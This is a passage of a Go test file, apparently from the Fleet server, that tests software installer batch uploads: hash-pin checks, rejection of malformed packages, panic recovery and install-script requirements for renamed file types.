		t.Run(tc.name, func(t *testing.T) {
			r := runFMARecoveryBatch(t, fmaRecoveryBatchOptions{cached: true, pin: tc.pin, platform: tc.platform, version: tc.version})
			require.Equal(t, batchSetCompleted, r.status)
			require.EqualValues(t, 1, r.downloads)
			require.Equal(t, []byte("installer bytes"), r.stored, "hashing must rewind before Put")
			require.Len(t, r.applied, 1)
			require.False(t, r.applied[0].FMAVersionCached)
			require.Equal(t, "1.0", r.applied[0].Version)
		})
	}
}

func TestSoftwareBatchUploadFMAHashMismatch(t *testing.T) {
	for _, tc := range []struct {
		name, pin string
		cached    bool
	}{
		{name: "uncached"}, {name: "cached", cached: true},
		{name: "literal pin", pin: "1.0", cached: true},
		{name: "caret fallback", pin: "^1", cached: true},
	} {
		t.Run(tc.name, func(t *testing.T) {
			version := "1.0"
			if tc.pin == "^1" {
				version = "2.0"
			}
			r := runFMARecoveryBatch(t, fmaRecoveryBatchOptions{cached: tc.cached, pin: tc.pin, version: version, hash: strings.Repeat("a", 64)})
			require.Contains(t, r.status, batchSetFailedPrefix)
			require.Contains(t, r.status, "mismatch in maintained app SHA256 hash")
			require.False(t, r.store.PutFuncInvoked)
			require.False(t, r.ds.BatchSetSoftwareInstallersFuncInvoked)
			require.False(t, r.ds.BatchSetInHouseAppsInstallersFuncInvoked)
		})
	}
}

func TestSoftwareBatchUploadFMADryRunMissingBytes(t *testing.T) {
	r := runFMARecoveryBatch(t, fmaRecoveryBatchOptions{cached: true, dryRun: true})
	require.Equal(t, batchSetCompleted, r.status)
	require.EqualValues(t, 1, r.downloads)
	require.False(t, r.store.PutFuncInvoked)
	require.False(t, r.ds.BatchSetSoftwareInstallersFuncInvoked)
}

func TestSoftwareBatchUploadFMAExistsError(t *testing.T) {
	r := runFMARecoveryBatch(t, fmaRecoveryBatchOptions{cached: true, existsErr: errors.New("AccessDenied")})
	require.Contains(t, r.status, "AccessDenied")
	require.Zero(t, r.downloads)
	require.False(t, r.store.PutFuncInvoked)
	require.False(t, r.ds.BatchSetSoftwareInstallersFuncInvoked)
}

func TestSoftwareBatchUploadFMALatestHashRewinds(t *testing.T) {
	body, err := os.ReadFile("testdata/dummy_installer.pkg")
	require.NoError(t, err)
	r := runFMARecoveryBatch(t, fmaRecoveryBatchOptions{body: body, version: "latest", platform: "darwin"})
	require.Equal(t, batchSetCompleted, r.status)
	require.Equal(t, body, r.stored)
	require.Len(t, r.applied, 1)
	require.Equal(t, "1.0.0", r.applied[0].Version)
}

func TestSoftwareBatchUploadFMALatestMalformedPackage(t *testing.T) {
	body, err := os.ReadFile("testdata/xar_no_data.pkg")
	require.NoError(t, err)
	r := runFMARecoveryBatch(t, fmaRecoveryBatchOptions{body: body, hash: noCheckHash, version: "latest", platform: "darwin"})
	require.Equal(t, batchSetFailedPrefix+"Uploaded file is not a valid installer package.", r.status)
	require.False(t, r.store.PutFuncInvoked)
}

func TestSoftwareBatchUploadFMANoCheckLatestRewinds(t *testing.T) {
	body, err := os.ReadFile("testdata/dummy_installer.pkg")
	require.NoError(t, err)
	r := runFMARecoveryBatch(t, fmaRecoveryBatchOptions{body: body, hash: noCheckHash, version: "latest", platform: "darwin"})
	require.Equal(t, batchSetCompleted, r.status)
	require.Equal(t, body, r.stored)
	require.Len(t, r.applied, 1)
	require.Equal(t, "1.0.0", r.applied[0].Version)
	require.Equal(t, fmt.Sprintf("%x", sha256.Sum256(body)), r.applied[0].StorageID)
}

// runURLBatch serves body at a URL, runs a one-entry batch for it and returns the batch status and the service logs.
func runURLBatch(t *testing.T, body []byte, sha256 string, prepare func(*mock.Store)) (status string, ds *mock.Store, logs string) {
	t.Helper()
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_, _ = w.Write(body)
	}))
	t.Cleanup(srv.Close)

	ds = new(mock.Store)
	ds.AppConfigFunc = func(ctx context.Context) (*fleet.AppConfig, error) { return &fleet.AppConfig{}, nil }
	ds.TeamLiteFunc = func(ctx context.Context, id uint) (*fleet.TeamLite, error) { return &fleet.TeamLite{ID: id}, nil }
	ds.GetTeamsWithInstallerByHashFunc = func(context.Context, string, string) (map[uint][]*fleet.ExistingSoftwareInstaller, error) {
		return nil, nil
	}
	ds.GetInstallerByTeamAndURLFunc = func(context.Context, *uint, string) (*fleet.ExistingSoftwareInstaller, error) { return nil, nil }
	ds.GetSoftwareInstallersPendingDeletionFunc = func(context.Context, *uint, []fleet.SoftwareTitleIdentifier) ([]fleet.DeletedSoftwarePackage, error) {
		return nil, nil
	}
	ds.BatchSetSoftwareInstallersFunc = func(context.Context, *uint, []*fleet.UploadSoftwareInstallerPayload) ([]uint, error) {
		return nil, nil
	}
	ds.BatchSetInHouseAppsInstallersFunc = func(context.Context, *uint, []*fleet.UploadSoftwareInstallerPayload) error { return nil }
	ds.ReconcileWindowsMaintainedAppSoftwareTitlesFunc = func(context.Context) error { return nil }
	if prepare != nil {
		prepare(ds)
	}

	var logBuf bytes.Buffer
	svc := newTestService(t, ds)
	svc.logger = slog.New(slog.NewTextHandler(&logBuf, nil))
	svc.keyValueStore, _ = inMemoryKeyValueStore()
	svc.softwareInstallStore = &mocksoftware.SoftwareInstallerStore{
		ExistsFunc: func(context.Context, string) (bool, error) { return false, nil },
		PutFunc:    func(context.Context, string, io.ReadSeeker) error { return nil },
	}

	svc.softwareBatchUpload("req-uuid", new(uint(1)), 1,
		[]*fleet.SoftwareInstallerPayload{{URL: srv.URL + "/app.pkg", SHA256: sha256, AlwaysDownload: true}}, false)
	got, err := svc.keyValueStore.Get(t.Context(), batchSoftwarePrefix+"req-uuid")
	require.NoError(t, err)
	require.NotNil(t, got)
	return *got, ds, logBuf.String()
}

func TestSoftwareBatchUploadMalformedPackage(t *testing.T) {
	dev_mode.SetOverride("FLEET_DEV_BATCH_RETRY_INTERVAL", "1ms", t)

	crafted, err := os.ReadFile("testdata/xar_no_data.pkg")
	require.NoError(t, err)
	valid, err := os.ReadFile("testdata/dummy_installer.pkg")
	require.NoError(t, err)
	validSum := sha256.Sum256(valid)
	craftedSum := sha256.Sum256(crafted)

	t.Run("crafted package fails the batch", func(t *testing.T) {
		status, ds, _ := runURLBatch(t, crafted, "", nil)
		require.Contains(t, status, batchSetFailedPrefix)
		require.Contains(t, status, "not a valid installer package")
		require.False(t, ds.BatchSetSoftwareInstallersFuncInvoked)
	})

	t.Run("pinned hash is checked before parsing", func(t *testing.T) {
		// A parse failure would report an invalid package instead of a mismatch.
		status, _, _ := runURLBatch(t, crafted, hex.EncodeToString(validSum[:]), nil)
		require.Contains(t, status, "does not match provided hash")
		require.NotContains(t, status, "not a valid installer package")
	})

	t.Run("pinned crafted package is still rejected", func(t *testing.T) {
		status, _, _ := runURLBatch(t, crafted, hex.EncodeToString(craftedSum[:]), nil)
		require.Contains(t, status, "not a valid installer package")
	})

	t.Run("valid package with matching pin", func(t *testing.T) {
		status, ds, _ := runURLBatch(t, valid, hex.EncodeToString(validSum[:]), nil)
		require.Equal(t, batchSetCompleted, status)
		require.True(t, ds.BatchSetSoftwareInstallersFuncInvoked)
	})

	t.Run("valid package without pin", func(t *testing.T) {
		status, _, _ := runURLBatch(t, valid, "", nil)
		require.Equal(t, batchSetCompleted, status)
	})
}

func TestSoftwareBatchUploadRecoversPanic(t *testing.T) {
	valid, err := os.ReadFile("testdata/dummy_installer.pkg")
	require.NoError(t, err)

	status, _, logs := runURLBatch(t, valid, "", func(ds *mock.Store) {
		ds.GetTeamsWithInstallerByHashFunc = func(context.Context, string, string) (map[uint][]*fleet.ExistingSoftwareInstaller, error) {
			panic("boom")
		}
	})
	require.Contains(t, status, batchSetFailedPrefix)
	require.Contains(t, status, "Couldn't process software package http://")
	require.Contains(t, status, "/app.pkg: unexpected error.")
	require.NotContains(t, status, "boom")
	require.NotContains(t, status, "goroutine")
	require.Contains(t, logs, "panic processing software package")
	require.Contains(t, logs, "stack=")
}

func TestUploadSoftwareInstallerScriptsRequiredByContent(t *testing.T) {
	ctx := authz_ctx.NewContext(t.Context(), &authz_ctx.AuthorizationContext{})
	ctx = viewer.NewContext(ctx, viewer.Viewer{User: &fleet.User{GlobalRole: new(fleet.RoleAdmin)}})
	ds := new(mock.Store)
	svc := newTestService(t, ds)

	// return an error from the installer store, so an upload that passes the script check ends there
	errPastScriptCheck := errors.New("reached the installer store")
	svc.softwareInstallStore = &mocksoftware.SoftwareInstallerStore{
		ExistsFunc: func(ctx context.Context, installerID string) (bool, error) {
			return false, errPastScriptCheck
		},
	}

	pkgFileDir := "../../../pkg/file/testdata/software-installers/"
	serviceDir := "../../../server/service/testdata/software-installers/"

	// upload each file without scripts under a name that matches or doesn't match its contents,
	cases := []struct {
		name          string
		installerPath string
		filename      string
		wantMessage   string
	}{
		{"exe has no scripts", pkgFileDir + "hello-world-installer.exe", "app.exe", "Install script is required for .exe packages."},
		{"exe renamed to ipa has no scripts", pkgFileDir + "hello-world-installer.exe", "app.ipa", "Install script is required for .exe packages."},
		{"exe renamed to pkg has no scripts", pkgFileDir + "hello-world-installer.exe", "app.pkg", "Install script is required for .exe packages."},
		{"exe renamed to uppercase ipa has no scripts", pkgFileDir + "hello-world-installer.exe", "app.IPA", "Install script is required for .exe packages."},
		{"tar.gz has no scripts", serviceDir + "test.tar.gz", "app.tar.gz", "Install script is required for .tar.gz packages."},
		{"tar.gz renamed to ipa has no scripts", serviceDir + "test.tar.gz", "app.ipa", "Install script is required for .tar.gz packages."},
		{"tar.gz renamed to exe has no scripts", serviceDir + "test.tar.gz", "app.exe", "Install script is required for .tar.gz packages."},
		{"ipa has no scripts", pkgFileDir + "ipa_test.ipa", "app.ipa", ""},
		{"ipa renamed to exe has no scripts", pkgFileDir + "ipa_test.ipa", "app.exe", ""},
		{"pkg renamed to ipa has no scripts", serviceDir + "EchoApp.pkg", "app.ipa", ""},
		{"msi renamed to ipa has no scripts", serviceDir + "fleet-osquery.msi", "app.ipa", ""},
		{"deb renamed to ipa has no scripts", serviceDir + "vim.deb", "app.ipa", ""},
		{"rpm renamed to ipa has no scripts", serviceDir + "ruby.rpm", "app.ipa", ""},
	}

	teamIDs := map[string]*uint{"no team": nil, "team": new(uint(1))}

	for _, c := range cases {
		for teamName, teamID := range teamIDs {
			t.Run(c.name+" for "+teamName, func(t *testing.T) {
				tfr, err := fleet.NewKeepFileReader(c.installerPath)
				require.NoError(t, err)
				defer tfr.Close()

				_, err = svc.UploadSoftwareInstaller(ctx, &fleet.UploadSoftwareInstallerPayload{
					InstallerFile: tfr,
					Filename:      c.filename,
					TeamID:        teamID,
				})

				if c.wantMessage == "" {
					require.ErrorIs(t, err, errPastScriptCheck)
					return
				}
				badRequest, ok := errors.AsType[*fleet.BadRequestError](err)
				require.True(t, ok)
				require.Equal(t, c.wantMessage, badRequest.Message)
			})
		}
	}
}
